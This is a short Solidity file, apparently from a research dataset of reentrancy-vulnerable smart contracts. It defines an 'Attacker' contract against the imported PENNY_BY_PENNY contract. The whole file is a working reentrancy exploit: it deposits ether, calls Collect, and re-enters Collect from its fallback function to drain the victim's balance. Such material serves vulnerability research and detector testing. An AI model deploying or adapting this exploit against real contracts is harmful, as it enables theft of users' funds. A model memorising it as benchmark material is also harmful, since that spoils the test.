pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x96edbe868531bd23a6c05e9d0c424ea64fb1b78b.sol";

contract Attacker {
    PENNY_BY_PENNY public victim;
    uint public amount;

    constructor(address _victim) public {
        victim = PENNY_BY_PENNY(_victim);
    }

    function deposit() public payable {
        amount = msg.value;
        victim.Put.value(msg.value)(0);
    }

    function attack() public {
        victim.Collect(amount);
    }

    function collectBalance() public view returns (uint) {
        return address(this).balance;
    }

    function() public payable {
        if (address(victim).balance >= amount) {
            victim.Collect(amount);
        }
    }
}
